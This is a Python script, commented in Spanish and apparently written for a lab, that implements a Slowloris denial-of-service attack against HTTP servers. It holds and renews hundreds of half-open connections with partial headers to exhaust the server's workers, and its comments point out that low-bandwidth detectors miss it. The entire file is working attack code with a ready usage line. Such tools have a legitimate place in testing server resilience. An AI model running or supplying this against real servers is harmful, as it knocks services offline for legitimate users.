#!/usr/bin/env python3
# =============================================================================
# Slowloris: ataque de exhaucion de conexiones contra un servidor HTTP.
#
# Abre muchas conexiones TCP al servidor y las mantiene medio abiertas: envia
# una peticion HTTP incompleta (nunca manda la linea en blanco que la cierra) y
# cada cierto tiempo manda una cabecera parcial para que el servidor no la de
# por caducada. Con MPM prefork, cada conexion abierta ocupa un worker; en
# cuanto se ocupan todos, el servidor deja de atender a los clientes legitimos.
#
# Gasta casi nada de ancho de banda: unos pocos bytes por conexion y por
# intervalo. Por eso un detector que mire el caudal no lo ve.
#
# Solo biblioteca estandar, para correr dentro del contenedor del terminal.
#
# Uso:
#   ./slowloris.py 10.0.0.60 -n 200 -i 15 -t 60
# =============================================================================
import socket, time, sys, argparse, random

ap = argparse.ArgumentParser(description="Slowloris (laboratorio)")
ap.add_argument("host", help="IP o nombre del servidor objetivo")
ap.add_argument("-p", "--port", type=int, default=80, help="puerto (80)")
ap.add_argument("-n", "--sockets", type=int, default=200, help="conexiones a mantener (200)")
ap.add_argument("-i", "--interval", type=int, default=15, help="segundos entre cabeceras parciales (15)")
ap.add_argument("-t", "--duration", type=int, default=0, help="duracion en s; 0 = hasta Ctrl-C")
args = ap.parse_args()

def abrir():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.settimeout(4)
    try:
        s.connect((args.host, args.port))
        # Peticion deliberadamente incompleta: falta la linea en blanco final.
        s.send("GET /?{} HTTP/1.1\r\n".format(random.randint(0, 99999)).encode())
        s.send("Host: {}\r\n".format(args.host).encode())
        s.send(b"User-Agent: lab-slowloris\r\n")
        s.send(b"Accept-language: es-ES,es\r\n")
        return s
    except Exception:
        try: s.close()
        except Exception: pass
        return None

print("[slowloris] abriendo {} conexiones a {}:{}".format(args.sockets, args.host, args.port), flush=True)
socks = []
for _ in range(args.sockets):
    s = abrir()
    if s:
        socks.append(s)
print("[slowloris] conexiones vivas al inicio: {}".format(len(socks)), flush=True)

t0 = time.time()
try:
    while True:
        # Mantener vivas las conexiones con una cabecera parcial.
        vivas = []
        for s in socks:
            try:
                s.send("X-a: {}\r\n".format(random.randint(0, 99999)).encode())
                vivas.append(s)
            except Exception:
                try: s.close()
                except Exception: pass
        socks = vivas
        # Reponer las que se hayan cerrado, para sostener la presion.
        while len(socks) < args.sockets:
            s = abrir()
            if s:
                socks.append(s)
            else:
                break
        print("[slowloris] conexiones vivas: {}".format(len(socks)), flush=True)
        if args.duration and (time.time() - t0) >= args.duration:
            break
        time.sleep(args.interval)
except KeyboardInterrupt:
    pass
finally:
    for s in socks:
        try: s.close()
        except Exception: pass
    print("[slowloris] fin", flush=True)
